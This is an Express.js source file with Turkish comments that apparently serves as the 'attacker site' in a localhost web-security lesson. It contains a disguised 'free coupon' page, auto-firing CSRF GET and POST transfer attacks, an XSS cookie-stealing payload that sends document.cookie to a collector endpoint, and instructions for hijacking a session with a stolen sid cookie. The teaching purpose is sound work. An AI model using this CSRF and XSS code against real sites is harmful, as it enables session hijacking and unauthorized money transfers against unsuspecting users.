// "Saldırgan" sitesi – http://127.0.0.1:4000
// localhost:3000 ile 127.0.0.1:4000 farklı SİTE sayılır (SameSite testleri için önemli).
// YALNIZCA DERS İÇİNDİR.

const express = require('express');
const app = express();
const HEDEF = process.env.HEDEF || 'http://localhost:3000';
const calinanlar = [];

app.get('/', (req, res) => {
  res.send(`<!doctype html><html lang="tr"><head><meta charset="utf-8"><title>Bedava Yemek Kuponu!</title></head>
<body style="font-family:system-ui;max-width:720px;margin:32px auto">
<h1>🎁 Bedava yemek kuponu kazandınız!</h1>
<p>Bu sayfa saldırgan sitesidir. Senaryolar:</p>
<ol>
<li><a href="/csrf-get">CSRF – GET ile aktarım</a> (SameSite=Lax bunu engellemez)</li>
<li><a href="/csrf-post">CSRF – otomatik gönderilen POST formu</a></li>
<li><a href="/calinanlar">XSS ile çalınan cookie’ler</a></li>
</ol>
<p>XSS yükü (ziyaretçi defterine yapıştırın):</p>
<pre style="background:#eee;padding:12px;white-space:pre-wrap">&lt;img src=x onerror="new Image().src='http://127.0.0.1:4000/topla?c='+encodeURIComponent(document.cookie)"&gt;</pre>
</body></html>`);
});

app.get('/csrf-get', (req, res) => {
  // Üst düzey gezinme: tarayıcı Lax cookie'yi gönderir
  res.send(`<!doctype html><meta charset="utf-8"><p>Kuponunuz hazırlanıyor…</p>
<script>location.href='${HEDEF}/aktar?alici=saldirgan&miktar=50'</script>`);
});

app.get('/csrf-post', (req, res) => {
  res.send(`<!doctype html><meta charset="utf-8"><p>Kuponunuz hazırlanıyor…</p>
<form action="${HEDEF}/aktar" method="POST">
<input type="hidden" name="alici" value="saldirgan"><input type="hidden" name="miktar" value="100">
</form><script>document.forms[0].submit()</script>`);
});

app.get('/topla', (req, res) => {
  const c = String(req.query.c || '');
  calinanlar.push({ zaman: new Date().toLocaleTimeString('tr-TR'), cookie: c });
  console.log(`[ÇALINAN COOKIE] ${c || '(boş – HttpOnly olabilir)'}`);
  res.status(204).end();
});

app.get('/calinanlar', (req, res) => {
  const satirlar = calinanlar.map((x) => `<li>${x.zaman}: <code>${x.cookie.replace(/</g, '&lt;') || '(boş)'}</code></li>`).join('');
  res.send(`<!doctype html><meta charset="utf-8"><h1>Çalınan cookie’ler</h1><ul>${satirlar || '<li>Henüz yok</li>'}</ul>
<p>Değeri DevTools → Application → Cookies’ten başka bir tarayıcıdaki <code>sid</code> cookie’sine yapıştırın: oturum ele geçirilir.</p>`);
});

app.listen(4000, '127.0.0.1', () => console.log('Saldırgan sitesi: http://127.0.0.1:4000'));
